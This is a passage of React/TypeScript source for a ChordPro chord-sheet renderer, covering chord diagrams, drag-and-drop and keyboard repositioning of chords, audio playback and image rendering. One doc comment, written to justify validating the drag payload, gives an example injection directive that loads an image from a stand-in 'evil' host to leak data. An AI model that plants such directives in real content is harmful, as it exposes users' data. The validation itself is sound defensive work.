          className="chord-diagram-popover"
          role="tooltip"
          notFoundFallback={null}
          loadingFallback={null}
          errorFallback={null}
        />
      </span>
    );
  }

  // inline: the compact diagram stands in for the chord name, so the
  // diagram itself is the play button. Hand `<ChordDiagram>` a config that
  // auditions the RAW name (see `audioName` above) regardless of the
  // `display`-spelled `chordName` it renders. `playPitches` is forwarded to
  // the parent so the diagram sounds its own concrete voicing (#2736): the
  // child `<ChordDiagram>` resolves the drawn diagram's pitches and hands them
  // here. The `play` fallback still uses the raw chord name for older bundles
  // / unparseable displays where no diagram pitches resolve.
  const parentPlayPitches = chordAudio?.playPitches;
  const inlineAudio: ChordAudioConfig | null = audioOn
    ? {
        enabled: true,
        play: () => chordAudio?.play(audioName),
        playPitches: parentPlayPitches ? (p: number[]) => parentPlayPitches(p) : undefined,
      }
    : null;
  return (
    <span
      className="chord chord-block-inline-diagram"
      style={chordStyle ?? undefined}
      {...(dragProps ?? {})}
    >
      <ChordDiagram
        chord={chordName}
        instrument={instrument}
        orientation={orientation}
        defines={defines}
        compact
        className="chord-block-diagram"
        chordAudio={inlineAudio}
        notFoundFallback={nameNode}
        loadingFallback={nameNode}
        errorFallback={() => nameNode}
      />
    </span>
  );
}

interface DropTarget {
  segmentIdx: number;
  charOffset: number;
}

/**
 * Stateful body of a chord-bearing or chord-less lyrics line.
 * Promoted from a plain function builder to a real component so
 * it can hold the drag-over drop-indicator state — without
 * that state every dragover would have to re-render the whole
 * walker tree.
 *
 * The `.line` root is the drop target (not individual `.lyrics`
 * spans) so dropping ANYWHERE on the line — chord row, lyric
 * row, or the visual gap between segments — works. The drop
 * coordinate is computed by walking from `event.target` up to
 * the nearest `.chord-block` ancestor, locating its `.lyrics`
 * sibling, and mapping the pointer X to a character offset
 * inside that lyric text via the standard caret-from-point
 * APIs. So a drop on the chord row "Am" lands on the lyric
 * character DIRECTLY BELOW "Am" — what the eye expects.
 *
 * While a drag is active, a `<span class="drop-indicator">` is
 * rendered inside the matching `.lyrics` so the user sees
 * precisely which lyric character the chord will land on.
 */
function LyricsLine({
  line,
  fmt,
  lyricsOverride,
  caret,
  reposition,
  className,
  'data-source-line': dataSourceLine,
  diagrams,
  chordAudio,
}: LyricsLineProps): JSX.Element {
  const [dropTarget, setDropTarget] = useState<DropTarget | null>(null);
  // Pre-walk segments to record per-chord source columns and
  // per-segment lyrics-offset starts. Memoised so dragover-driven
  // re-renders don't re-walk on every event.
  const segmentLayout = useMemo(
    () =>
      // Single source of truth for the chord coordinate space, shared
      // with `resolveSelectedChord` (chord-sheet) so the two cannot
      // drift — see chordLayoutForLine. Mapped to this component's
      // existing field names to keep downstream call sites unchanged.
      chordLayoutForLine(line.segments).layout.map((l) => ({
        chordSourceColumn: l.sourceColumn,
        chordBracketLength: l.bracketLength,
        lyricsOffsetStart: l.lyricsOffsetStart,
      })),
    [line.segments],
  );

  // ---- Click-to-focus + nudge state (#2614) ----------------------
  // Chord-bearing segments in left-to-right order, paired with the
  // lyrics offset of each chord. This is the coordinate space the
  // nudge math (`chord-source-edit`) operates in.
  const chordSegments = useMemo(() => {
    const out: Array<{ segmentIdx: number; offset: number }> = [];
    line.segments.forEach((seg, i) => {
      if (seg.chord) out.push({ segmentIdx: i, offset: segmentLayout[i].lyricsOffsetStart });
    });
    return out;
  }, [line.segments, segmentLayout]);
  const chordOffsets = useMemo(() => chordSegments.map((c) => c.offset), [chordSegments]);
  const totalLyrics = useMemo(
    () => line.segments.reduce((n, s) => n + s.text.length, 0),
    [line.segments],
  );

  const nudgeCtx = reposition?.nudge ?? null;
  const selected = nudgeCtx?.selected ?? null;
  const isSelectedLine =
    reposition != null && selected != null && selected.line === reposition.sourceLine;
  // Re-locate the selected chord on every render: a nudge mutates
  // the source, which re-parses into different segments, so the
  // chord's segment index is NOT stable — only its (offset, ordinal)
  // identity is. `-1` means the selection no longer resolves (e.g.
  // the source was edited out from under a stale selection); the
  // line then renders no controls.
  const focusedChordIdx =
    isSelectedLine && selected != null
      ? findChordByOffsetOrdinal(chordOffsets, selected.offset, selected.ordinal)
      : -1;
  const focusedSegmentIdx = focusedChordIdx >= 0 ? chordSegments[focusedChordIdx].segmentIdx : -1;

  // DOM focus is driven programmatically from the selection so it
  // survives the nudge re-render (the old chord span is destroyed
  // and a new one created at the moved position). The ref points at
  // whichever chord span is currently selected; the effect focuses
  // it when the selection nonce advances (a user select / nudge)
  // and the segment has resolved — never on an incidental re-render.
  const focusedSpanRef = useRef<HTMLSpanElement | null>(null);
  const handledNonceRef = useRef<number>(-1);
  useEffect(() => {
    // When this line is not (or no longer) the selected line, reset
    // the handled-nonce so a FUTURE selection of this line refocuses
    // even if its nonce repeats a previously-handled value. The nonce
    // sequence depends on the host: the standalone <ChordSheet> writes
    // `(cur?.nonce ?? 0) + 1`, so it restarts at 1 after a full deselect
    // (`cur` null, via Escape / click-outside); the caret-driven
    // useChordEditor host uses a monotonic counter that never resets.
    // This reset covers BOTH — without it a select → deselect →
    // reselect-the-same-chord cycle could match a stale handled value
    // and skip the programmatic refocus.
    // Do NOT reset while the segment is merely unresolved mid-reparse
    // (isSelectedLine true, focusedSegmentIdx < 0) — that transient
    // must still refocus once the new AST lands.
    if (!isSelectedLine) {
      handledNonceRef.current = -1;
      return;
    }
    if (selected == null || focusedSegmentIdx < 0) return;
    if (selected.nonce === handledNonceRef.current) return;
    handledNonceRef.current = selected.nonce;
    focusedSpanRef.current?.focus();
  }, [isSelectedLine, focusedSegmentIdx, selected]);

  // Select the chord in `segmentIdx`. This is an IDEMPOTENT select, not
  // a toggle: clicking a chord makes it THE selected chord with a fresh
  // nonce so the focus / scroll / caret-restore effects re-fire; re-
  // clicking the already-selected chord returns early (no nonce bump, no
  // churn) rather than clearing the selection.
  //
  // Why not a toggle: chord audio turns a chord into a "click to hear"
  // control, and a toggle would make the second audition click clear the
  // editing target — the two features would fight on one gesture. An
  // idempotent select lets click-to-hear and click-to-edit coexist.
  // Deselection is a separate gesture: Escape (below), click-outside or
  // the inspector ✕ (standalone <ChordSheet>), or moving the editor caret
  // off the chord (caret-driven hosts, which already ignore a null
  // selection write).
  const selectChordAt = (segmentIdx: number): void => {
    if (!reposition || !nudgeCtx) return;
    const offset = segmentLayout[segmentIdx].lyricsOffsetStart;
    let ordinal = 0;
    for (const c of chordSegments) {
      if (c.segmentIdx === segmentIdx) break;
      if (c.offset === offset) ordinal++;
    }
    const cur = nudgeCtx.selected;
    // Already THE selected chord: a re-click is a selection no-op — it
    // stays selected (no `null` write, so it cannot clear) and skips the
    // nonce bump so the focus / scroll effects don't churn. The audio
    // audition still fires because the caller plays BEFORE calling this.
    if (
      cur != null &&
      cur.line === reposition.sourceLine &&
      cur.offset === offset &&
      cur.ordinal === ordinal
    ) {
      return;
    }
    nudgeCtx.setSelected({
      line: reposition.sourceLine,
      offset,
      ordinal,
      nonce: (cur?.nonce ?? 0) + 1,
    });
  };

  // Move the selected chord one lyric character in `direction`.
  // Reuses the drag-and-drop `onChordReposition` pipeline so the
  // source mutation goes through the exact same `applyChordReposition`
  // path, then advances the selection to the chord's new position so
  // it stays selected for the next tap / key press.
  const nudge = (direction: -1 | 1): void => {
    // `focusedChordIdx < 0` guards the brief window after a nudge when
    // the selection has advanced but the source has not finished
    // re-parsing (the host applies `onChordReposition` → new source →
    // async AST). Dropping the press here is deliberate and safe:
    // the move's `fromColumn` / `fromLength` are read from the CURRENT
    // (stale) AST, so acting before the re-parse lands would target
    // the wrong source span. A held arrow key may therefore skip a
    // repeat; a normal tap (interval ≫ one render cycle) never does.
    if (!reposition || !nudgeCtx || focusedChordIdx < 0 || selected == null) return;
    const otherOffsets = chordOffsets.filter((_, idx) => idx !== focusedChordIdx);
    const moved = chordSegments[focusedChordIdx];
    const seg = line.segments[moved.segmentIdx];
    const layout = segmentLayout[moved.segmentIdx];
    const result = buildChordNudge({
      sourceLine: reposition.sourceLine,
      chordName: seg.chord?.name ?? '',
      sourceColumn: layout.chordSourceColumn,
      bracketLength: layout.chordBracketLength,
      currentOffset: selected.offset,
      otherOffsets,
      totalLyrics,
      direction,
    });
    if (!result) return;
    reposition.onChordReposition(result.event);
    nudgeCtx.setSelected({
      line: reposition.sourceLine,
      offset: result.offset,
      ordinal: result.ordinal,
      nonce: selected.nonce + 1,
    });
  };

  // Keyboard control for a chord span. Enter / Space selects that chord
  // (idempotent — matches the click model, not a toggle); once selected,
  // ArrowLeft / ArrowRight nudge it and Escape clears the selection.
  const chordKeyHandler =
    (segmentIdx: number) => (event: ReactKeyboardEvent<HTMLSpanElement>): void => {
      if (!reposition || !nudgeCtx) return;
      const { key } = event;
      if (key === 'Enter' || key === ' ') {
        event.preventDefault();
        selectChordAt(segmentIdx);
        return;
      }
      if (segmentIdx !== focusedSegmentIdx) return;
      if (key === 'ArrowLeft') {
        event.preventDefault();
        nudge(-1);
      } else if (key === 'ArrowRight') {
        event.preventDefault();
        nudge(1);
      } else if (key === 'Escape') {
        event.preventDefault();
        nudgeCtx.setSelected(null);
      }
    };

  const lineHasChords = line.segments.some((s) => s.chord !== null);
  const chordStyle = elementStyleToCss(fmt.chord);
  const textStyle = lyricsOverride ?? elementStyleToCss(fmt.text);

  // Caret marker injection — chord row vs lyrics row. The
  // marker uses `position: absolute` and relies on the parent
  // `.chord` / `.lyrics` being `position: relative` (set in
  // `styles.css`).
  const renderMarker = (ratio: number): JSX.Element => (
    <span
      key="__caret-marker"
      className="caret-marker"
      aria-hidden="true"
      style={{ left: `${ratio * 100}%` }}
    />
  );

  // Line-level drop handlers. Attached to the `.line` root so a
  // drop on EITHER row (chord or lyrics) of EITHER segment lands
  // on the correct character. Without this consolidation,
  // dropping on the chord-row `.chord` span would be a no-op
  // and the user would have to aim at the narrow `.lyrics` row.
  const handleLineDragOver = reposition
    ? (event: ReactDragEvent<HTMLDivElement>) => {
        if (!event.dataTransfer.types.includes(CHORD_DRAG_MIME)) return;
        event.preventDefault();
        event.dataTransfer.dropEffect = event.altKey ? 'copy' : 'move';
        const target = findDropTargetInLine(event, line.segments);
        if (target) setDropTarget(target);
      }
    : undefined;

  const handleLineDragLeave = reposition
    ? (event: ReactDragEvent<HTMLDivElement>) => {
        // Only clear when leaving the whole line. Crossing into a
        // descendant fires dragleave on the parent with
        // `relatedTarget` set to the descendant; the indicator
        // should stay visible in that case.
        const next = event.relatedTarget as Node | null;
        if (next && event.currentTarget.contains(next)) return;
        setDropTarget(null);
      }
    : undefined;

  const handleLineDrop = reposition
    ? (event: ReactDragEvent<HTMLDivElement>) => {
        const raw = event.dataTransfer.getData(CHORD_DRAG_MIME);
        if (!raw) return;
        let parsed: unknown;
        try {
          parsed = JSON.parse(raw);
        } catch {
          setDropTarget(null);
          return;
        }
        // Validate the payload before touching the editor
        // source. A cross-origin drag source can forge our
        // mime; the schema check is the trust boundary.
        if (!isValidChordDragPayload(parsed)) {
          setDropTarget(null);
          return;
        }
        const payload = parsed;
        event.preventDefault();
        const target = findDropTargetInLine(event, line.segments);
        setDropTarget(null);
        if (!target) return;
        const segLayout = segmentLayout[target.segmentIdx];
        // The chord lands at this lyrics offset. Clamp to the line's
        // total so a drop past the last character resolves to the same
        // trailing offset `applyChordReposition` snaps it to — keeping
        // the post-drop selection on the chord rather than at a phantom
        // offset that would fail to re-resolve.
        const toLyricsOffset = Math.min(
          segLayout.lyricsOffsetStart + target.charOffset,
          totalLyrics,
        );
        reposition.onChordReposition({
          fromLine: payload.fromLine,
          fromColumn: payload.fromColumn,
          fromLength: payload.fromLength,
          toLine: reposition.sourceLine,
          toLyricsOffset,
          chord: payload.chord,
          copy: event.altKey,
          // Guard the move's removal against the dragged chord's own
          // token, so a stale / drifted `from` span no-ops instead of
          // corrupting (copy removes nothing, so no guard needed).
          expected: event.altKey ? undefined : payload.chord,
        });
        // Keep the dropped chord selected (parity with the keyboard
        // nudge, which advances the selection to the moved chord). The
        // consumer applies `onChordReposition` → new source → re-parse;
        // the walker then re-locates this chord by its (offset, ordinal)
        // identity. A copy or a cross-line move removes nothing from this
        // (destination) line, so every current chord at the offset
        // counts; a same-line move excludes the dragged chord, located
        // by its source column. `nudgeCtx` is absent in drag-only mode
        // (no selection state wired) — then there is nothing to select.
        if (nudgeCtx) {
          const isSameLineMove = !event.altKey && payload.fromLine === reposition.sourceLine;
          const removedIndex = isSameLineMove
            ? chordSegments.findIndex(
                (c) => segmentLayout[c.segmentIdx].chordSourceColumn === payload.fromColumn,
              )
            : -1;
          const ordinal = repositionedChordOrdinal(toLyricsOffset, chordOffsets, removedIndex);
          nudgeCtx.setSelected({
            line: reposition.sourceLine,
            offset: toLyricsOffset,
            ordinal,
            nonce: (selected?.nonce ?? 0) + 1,
          });
        }
      }
    : undefined;

  // Line-level caret marker for chord-less lines (`caret.row ===
  // 'line'`). For chord-bearing lines this branch is unused —
  // the marker is embedded inside the matching `.chord` /
  // `.lyrics` sub-element below.
  const lineMarker =
    caret && caret.row === 'line' ? renderMarker(caret.lineRatio) : null;
  // Layout contract for inline diagrams: the chord-block
  // flex items must bottom-align so every `.lyrics` row sits on the
  // same baseline regardless of the (tall) compact diagram stacked
  // above the chord-bearing blocks. Without this, a chord-less block
  // — which has only a `.lyrics` row and no diagram above it — keeps
  // the line's default top alignment and its lyric floats up level
  // with the diagrams instead of the lyric row. The `align-items:
  // flex-end` is applied via the `.line--inline-diagrams` CSS rule,
  // gated to `inline` mode so regular and hover layouts (whose chord
  // row is only ~1em tall) are unaffected. Appended to the base
  // className the component already builds so the `line line--active`
  // / `data-source-line` decoration `pushElement` clones in survives.
  const baseClassName = className ?? 'line';
  const rootClassName =
    diagrams?.mode === 'inline' ? `${baseClassName} line--inline-diagrams` : baseClassName;
  return (
    <div
      className={rootClassName}
      data-source-line={dataSourceLine}
      onDragOver={handleLineDragOver}
      onDragLeave={handleLineDragLeave}
      onDrop={handleLineDrop}
    >
      {lineMarker}
      {line.segments.map((segment, i) => {
        const chordMarker =
          caret && caret.row === 'chord' && caret.segmentIdx === i
            ? renderMarker(caret.withinRatio)
            : null;
        const segLayout = segmentLayout[i];
        // Chord-audio is additive (#2650 follow-up): it no longer
        // suppresses drag, so a chord stays draggable-to-reposition
        // while audio is on. Drag (a `dragstart` gesture) and the
        // tap-to-hear click are distinct events — the same coexistence
        // the selection interaction already relies on — so they do not
        // collide.
        const chordDragProps =
          reposition && segment.chord
            ? buildChordDragProps(
                segment.chord,
                segLayout.chordSourceColumn,
                segLayout.chordBracketLength,
                reposition.sourceLine,
              )
            : null;
        // Per-segment lyrics-row caret offset (0-indexed
        // character) when the caret lands inside this segment.
        // Inline char-span placement (in `renderLyricsTextWithChars`)
        // uses this to drop the marker BETWEEN characters
        // exactly, rather than at a `left: X%` approximation
        // that drifts onto a glyph under proportional fonts.
        const caretCharOffset =
          caret && caret.row === 'lyrics' && caret.segmentIdx === i
            ? caret.charOffset
            : null;
        // Per-segment drop-target character offset when the
        // user is dragging another chord over this segment.
        // Outlines the targeted character span in a dashed
        // crimson border so the user sees WHICH character
        // the chord will land above, instead of a thin
        // vertical bar at an approximate position.
        const dropCharOffset =
          dropTarget && dropTarget.segmentIdx === i
            ? dropTarget.charOffset
            : null;
        // Click-to-focus + nudge wiring (#2614 / #2622). Every real
        // chord span becomes a toggle button that selects the chord;
        // the selected one paints as a solid crimson badge, takes the
        // auto-focus ref + keyboard handler, and opens the left-docked
        // chord-editor inspector (rendered by the host, not here — see
        // `ChordSheet`). Off unless the consumer wired
        // `onChordReposition` + `setChordSelection`.
        const isRealChord = segment.chord != null;
        const isFocusedChord =
          reposition != null && isRealChord && i === focusedSegmentIdx;
        // Chord-audio (#2650) is ADDITIVE, not a separate mode: when the
        // consumer turns it on, chord playback layers on top of whatever
        // interaction is already wired (selection / drag / nudge) rather
        // than replacing it. So with audio on, clicking a chord both
        // sounds it AND selects it for editing — the editing panel stays
        // usable while audio plays (#2652 follow-up). When no selection
        // is wired (e.g. a preview-only host), the chord is a pure play
        // button.
        const isAnnotation =
          segment.chord != null && isAnnotationName(segment.chord.name);
        const audioEnabled = Boolean(chordAudio?.enabled) && isRealChord && !isAnnotation;
        const selectionEnabled = reposition != null && nudgeCtx != null && isRealChord;
        const playChord = (el: HTMLElement): void => {
          chordAudio?.play(segment.chord?.name ?? '');
          pulseChordElement(el);
        };
        const clearRinging = (e: ReactAnimationEvent): void => {
          (e.currentTarget as HTMLElement).classList.remove('chord--ringing');
        };
        let chordInteractiveProps:
          | {
              tabIndex: number;
              role: 'button';
              'aria-pressed'?: boolean;
              'aria-label'?: string;
              'data-chord'?: string;
              onClick: (e: ReactMouseEvent) => void;
              onKeyDown: (e: ReactKeyboardEvent) => void;
              onAnimationEnd?: (e: ReactAnimationEvent) => void;
            }
          | null = null;
        if (selectionEnabled) {
          // Selection is the primary interaction; audio (when on) is a
          // side effect of activating the chord, plus a descriptive
          // label + the `data-chord` hook + ring cleanup the audio path
          // needs.
          //
          // Visual feedback in this combined mode is the crimson SELECTED
          // badge, not the audio-only scale-pulse: activating the chord
          // mutates the selection, so React re-renders the span with a
          // new `className` and overwrites the imperatively-added
          // `.chord--ringing` before it paints. The badge is itself
          // crimson, so the click still reads as "this chord fired". The
          // `onAnimationEnd` cleanup stays wired as a harmless safety for
          // the audio-only-style ring should a render ever NOT change the
          // class string.
          chordInteractiveProps = {
            tabIndex: 0,
            role: 'button',
            // aria-pressed communicates selection state (true = active
            // editing target). Strictly, aria-pressed implies a toggle —
            // re-pressing un-presses — but chord clicks are now idempotent
            // selects: re-click is a no-op; Escape / click-outside deselect.
            // Switching to aria-selected would require a composite widget
            // role change; the deviation is intentional and acceptable here.
            'aria-pressed': isFocusedChord,
            ...(audioEnabled
              ? {
                  // Combined select+play control: the label names BOTH
                  // actions so the accessible name does not describe only
                  // playback while `aria-pressed` tracks selection — the
                  // two affordances are fused on one element here.
                  'aria-label': `Edit and play chord ${segment.chord?.name ?? ''}`,
                  'data-chord': segment.chord?.name ?? '',
                  onAnimationEnd: clearRinging,
                }
              : {}),
            onClick: (e: ReactMouseEvent) => {
              e.stopPropagation();
              if (audioEnabled) playChord(e.currentTarget as HTMLElement);
              selectChordAt(i);
            },
            onKeyDown: (e: ReactKeyboardEvent) => {
              if (audioEnabled && (e.key === 'Enter' || e.key === ' ')) {
                playChord(e.currentTarget as HTMLElement);
              }
              chordKeyHandler(i)(e as ReactKeyboardEvent<HTMLSpanElement>);
            },
          };
        } else if (audioEnabled) {
          // Audio-only (no selection wired): the chord is a pure play
          // button.
          chordInteractiveProps = {
            tabIndex: 0,
            role: 'button',
            'aria-label': `Play chord ${segment.chord?.name ?? ''}`,
            'data-chord': segment.chord?.name ?? '',
            onClick: (e: ReactMouseEvent) => {
              e.stopPropagation();
              playChord(e.currentTarget as HTMLElement);
            },
            onKeyDown: (e: ReactKeyboardEvent) => {
              if (e.key === 'Enter' || e.key === ' ') {
                e.preventDefault();
                playChord(e.currentTarget as HTMLElement);
              }
            },
            onAnimationEnd: clearRinging,
          };
        }
        return (
          <span key={i} className="chord-block">
            {segment.chord ? (
              diagrams &&
              !isAnnotation &&
              (diagrams.mode === 'inline' || diagrams.mode === 'hover') ? (
                // chordsketch inline / hover diagram above the lyric.
                // `<ChordCell>` is a component so its
                // `useChordDiagram` hook can run per chord.
                //
                // The click-to-nudge controls (#2614) are NOT wired
                // into this branch: in inline / hover diagram mode the
                // chord cell is dedicated to the diagram interaction
                // (the inline diagram replaces the name; the hover
                // popover claims focus / hover), so a nudge toolbar
                // there would collide with it. Drag-to-reposition still
                // works here. This is a deliberate interaction
                // limitation, not a renderer-parity gap — the nudge UI
                // is React-only and has no Rust-renderer sibling.
                <ChordCell
                  mode={diagrams.mode}
                  chord={segment.chord}
                  marker={chordMarker}
                  chordStyle={chordStyle}
                  dragProps={chordDragProps ?? undefined}
                  instrument={diagrams.instrument}
                  orientation={diagrams.orientation}
                  defines={diagrams.defines}
                  // Chord-audio (#2686): in inline/hover diagram mode the
                  // diagram cell — not a chord-name span — is the play
                  // target, so the audio config is threaded into the cell
                  // (this branch never receives `chordInteractiveProps`).
                  chordAudio={audioEnabled ? chordAudio ?? null : null}
                />
              ) : (
                <span
                  className={
                    // Audio + selection are additive, so a chord can be
                    // both (crimson badge from `--selected`, play
                    // affordance from `--audio`).
                    [
                      'chord',
                      isFocusedChord ? 'chord--selected' : '',
                      audioEnabled ? 'chord--audio' : '',
                    ]
                      .filter(Boolean)
                      .join(' ')
                  }
                  style={chordStyle ?? undefined}
                  ref={isFocusedChord ? focusedSpanRef : undefined}
                  {...(chordDragProps ?? {})}
                  {...(chordInteractiveProps ?? {})}
                >
                  {chordMarker}
                  {renderChord(segment.chord)}
                </span>
              )
            ) : lineHasChords ? (
              <span
                className="chord"
                aria-hidden="true"
                style={chordStyle ?? undefined}
              >
                {chordMarker}
                {' '}
              </span>
            ) : null}
            <span className="lyrics" style={textStyle ?? undefined}>
              {renderLyricsTextWithChars(segment, caretCharOffset, dropCharOffset)}
            </span>
          </span>
        );
      })}
    </div>
  );
}

/**
 * From a dragover/drop event, locate which chord-block segment
 * the pointer is over and the character offset (in lyric
 * coordinates) within that segment. Walks up from
 * `event.target` to find the nearest `.chord-block`, then uses
 * the chord-block's `.lyrics` rect — NOT the `.chord` rect — to
 * map the pointer X to a character offset. So a drop on the
 * chord row resolves to the lyric character vertically below
 * it. Returns `null` when no chord-block ancestor is found
 * (the pointer is in the gap between blocks or has left the
 * line).
 */
function findDropTargetInLine(
  event: ReactDragEvent<HTMLDivElement>,
  segments: ChordproLyricsSegment[],
): DropTarget | null {
  let el = event.target as HTMLElement | null;
  while (el && !el.classList?.contains('chord-block')) {
    if (el === event.currentTarget) return null;
    el = el.parentElement;
  }
  if (!el || !el.parentElement) return null;
  const blocks = Array.from(el.parentElement.children).filter((c) =>
    (c as HTMLElement).classList?.contains('chord-block'),
  );
  const segmentIdx = blocks.indexOf(el);
  if (segmentIdx < 0 || segmentIdx >= segments.length) return null;
  const lyricsEl = el.querySelector(':scope > .lyrics') as HTMLElement | null;
  if (!lyricsEl) return null;
  const segmentTextLength = segments[segmentIdx].text.length;
  const charOffset = pointerToLyricCharOffset(
    lyricsEl,
    event.clientX,
    event.clientY,
    segmentTextLength,
  );
  return { segmentIdx, charOffset };
}

/**
 * Build the `draggable` / `onDragStart` props for a `.chord`
 * span. Sets `dataTransfer` with a custom JSON payload
 * describing the chord's source location and the chord name so
 * the drop handler can reconstruct a full
 * `ChordRepositionEvent`. `effectAllowed = 'copyMove'` lets the
 * user's Alt-modifier at drop time select between move and
 * copy semantics.
 */
function buildChordDragProps(
  chord: ChordproChord,
  sourceColumn: number,
  bracketLength: number,
  sourceLine: number,
): {
  draggable: true;
  onDragStart: (event: ReactDragEvent<HTMLSpanElement>) => void;
} {
  const payload: ChordDragPayload = {
    fromLine: sourceLine,
    fromColumn: sourceColumn,
    fromLength: bracketLength,
    chord: chord.name ?? '',
  };
  return {
    draggable: true,
    onDragStart: (event) => {
      event.dataTransfer.setData(CHORD_DRAG_MIME, JSON.stringify(payload));
      event.dataTransfer.effectAllowed = 'copyMove';
    },
  };
}

/** Custom mime type for the chord drag payload — disambiguates
 * our drags from OS file drags and from `text/plain` payloads
 * that other tabs might emit. Kept private to the package. */
const CHORD_DRAG_MIME = 'application/x-chordsketch-chord';

interface ChordDragPayload {
  fromLine: number;
  fromColumn: number;
  fromLength: number;
  chord: string;
}

/**
 * Validate a parsed `ChordDragPayload`. The dataTransfer mime
 * gate (`application/x-chordsketch-chord`) only proves the
 * payload claims to be ours — a cross-origin drag source can
 * forge that mime and stuff arbitrary content into the JSON
 * blob. Without validation, `applyChordReposition` would
 * happily interpolate the payload's `chord` field into the
 * ChordPro source, letting an attacker inject directives like
 * `{image: src="https://evil/?leak"}` via a drag-and-drop
 * gesture.
 *
 * Accepted shape:
 * - `fromLine` — integer ≥ 1
 * - `fromColumn` — integer ≥ 0
 * - `fromLength` — integer ≥ 0
 * - `chord` — non-empty string containing none of `[]{}<\n\r`
 *   (which would corrupt the ChordPro source structure).
 */
function isValidChordDragPayload(value: unknown): value is ChordDragPayload {
  if (typeof value !== 'object' || value === null) return false;
  const p = value as Record<string, unknown>;
  if (
    typeof p.fromLine !== 'number' ||
    !Number.isInteger(p.fromLine) ||
    p.fromLine < 1
  )
    return false;
  if (
    typeof p.fromColumn !== 'number' ||
    !Number.isInteger(p.fromColumn) ||
    p.fromColumn < 0
  )
    return false;
  if (
    typeof p.fromLength !== 'number' ||
    !Number.isInteger(p.fromLength) ||
    p.fromLength < 0
  )
    return false;
  if (typeof p.chord !== 'string' || p.chord.length === 0) return false;
  // Reject characters that would corrupt the ChordPro source
  // structure when interpolated as `[${chord}]`. ChordPro chord
  // names never contain these characters in any spec form, so
  // rejecting them is safe and prevents directive-injection
  // attacks through the drag payload.
  if (/[\[\]{}<\n\r]/.test(p.chord)) return false;
  return true;
}

/**
 * Resolve a clientX/Y pointer into a character offset within
 * the `<span class="lyrics">` element's text. Uses
 * `caretPositionFromPoint` (Firefox) / `caretRangeFromPoint`
 * (WebKit / Chromium) with a graceful fallback to a
 * width-proportional offset when neither is available. The
 * result is clamped to `[0, segmentTextLength]` so a drop past
 * the segment's visible edge maps to "right after the last
 * character" instead of overshooting into the next segment.
 */
function pointerToLyricCharOffset(
  target: HTMLElement,
  clientX: number,
  clientY: number,
  segmentTextLength: number,
): number {
  // Per-character rendering wraps each lyric char in its own
  // `.lyric-char` span (so each char is a distinct text node).
  // Walking `.lyric-char` siblings and picking the one whose
  // horizontal extent contains the pointer is the most direct
  // way to resolve a drop offset — `caretPositionFromPoint`
  // returns an offset RELATIVE TO whichever single-char text
  // node it lands on (so it's always 0 or 1) and not the full
  // segment offset we need.
  const charSpans = Array.from(
    target.querySelectorAll(':scope > .lyric-char'),
  ) as HTMLElement[];
  if (charSpans.length > 0) {
    for (let i = 0; i < charSpans.length; i++) {
      const r = charSpans[i].getBoundingClientRect();
      // If pointer is past the right edge of this char, keep
      // walking; the next char (or end-of-segment) is the
      // target.
      if (clientX > r.right) continue;
      // Pointer is at or before this char's right edge. Decide
      // which side of the char it lies on: < midpoint → before
      // this char (offset i); ≥ midpoint → after this char
      // (offset i+1).
      const mid = r.left + r.width / 2;
      return clientX < mid ? i : i + 1;
    }
    // Past all chars: pointer is at the far right of the
    // segment.
    return Math.min(segmentTextLength, charSpans.length);
  }
  // Fallback for legacy callers / segments rendered without
  // per-char wrapping (structured-span lyrics). Use the caret-
  // from-point APIs first, then a width-proportional ratio.
  const docAny = document as Document & {
    caretPositionFromPoint?: (
      x: number,
      y: number,
    ) => { offsetNode: Node; offset: number } | null;
    caretRangeFromPoint?: (x: number, y: number) => Range | null;
  };
  let nodeOffset: number | null = null;
  if (typeof docAny.caretPositionFromPoint === 'function') {
    const pos = docAny.caretPositionFromPoint(clientX, clientY);
    if (pos && target.contains(pos.offsetNode)) nodeOffset = pos.offset;
  } else if (typeof docAny.caretRangeFromPoint === 'function') {
    const range = docAny.caretRangeFromPoint(clientX, clientY);
    if (range && target.contains(range.startContainer)) {
      nodeOffset = range.startOffset;
    }
  }
  if (nodeOffset === null) {
    const rect = target.getBoundingClientRect();
    const ratio =
      rect.width > 0
        ? Math.min(1, Math.max(0, (clientX - rect.left) / rect.width))
        : 0;
    nodeOffset = Math.round(ratio * segmentTextLength);
  }
  return Math.max(0, Math.min(segmentTextLength, nodeOffset));
}

// ---- Comment line --------------------------------------------------

function renderComment(
  style: 'normal' | 'italic' | 'boxed' | 'highlight',
  text: string,
  key: number,
  textStyle: CSSProperties | null,
): JSX.Element {
  if (style === 'boxed') {
    return (
      <div key={key} className="comment-box" style={textStyle ?? undefined}>
        {text}
      </div>
    );
  }
  if (style === 'italic') {
    return (
      <p key={key} className="comment" style={textStyle ?? undefined}>
        <em>{text}</em>
      </p>
    );
  }
  if (style === 'highlight') {
    // `{highlight}` is the spec's stronger sibling of `{comment}` —
    // emit a `.comment.comment--highlight` so consumer stylesheets
    // can paint it distinctly (bold weight + yellow background,
    // etc.) without forking the base `.comment` rules. Sister-site
    // to the HTML renderer's `comment--highlight` class. The text
    // sits inside a `<mark>` so the HTML5 highlight semantics
    // (relevant text marked for reader attention) are conveyed to
    // assistive tech.
    return (
      <p
        key={key}
        className="comment comment--highlight"
        style={textStyle ?? undefined}
      >
        <mark>{text}</mark>
      </p>
    );
  }
  return (
    <p key={key} className="comment" style={textStyle ?? undefined}>
      {text}
    </p>
  );
}

// ---- Image directive -----------------------------------------------

function renderImage(attrs: ChordproImageAttributes, key: number): JSX.Element | null {
  if (!attrs.src || !isSafeHref(attrs.src)) {
    return null;
  }
  // Emit `width` / `height` as HTML attributes — sister-site to
  // `crates/render-html/src/lib.rs::render_image`, which writes
  // `width="64" height="64"` on the `<img>` tag. The previous
  // inline-style path passed unit-less numeric strings to React's
  // `style.width`, which the browser dropped as invalid CSS — so
  // `{image: ... width=64 height=64}` rendered at the asset's
  // natural size instead of the requested box.
  return (
    <img
      key={key}
      src={attrs.src}
      alt={attrs.title ?? ''}
      title={attrs.title ?? undefined}
      width={attrs.width ?? undefined}
      height={attrs.height ?? undefined}
    />
  );
}

// ---- Section state machine ----------------------------------------

const SECTION_TAG_TO_NAME: Partial<Record<ChordproDirectiveKind['tag'], string>> = {
  startOfChorus: 'chorus',
  startOfVerse: 'verse',
  startOfBridge: 'bridge',
  startOfTab: 'tab',
  startOfGrid: 'grid',
  startOfAbc: 'abc',
  startOfLy: 'ly',
  startOfTextblock: 'textblock',
  startOfMusicxml: 'musicxml',
  startOfSvg: 'svg',
};

const END_TAG_TO_NAME: Partial<Record<ChordproDirectiveKind['tag'], string>> = {
  endOfChorus: 'chorus',
  endOfVerse: 'verse',
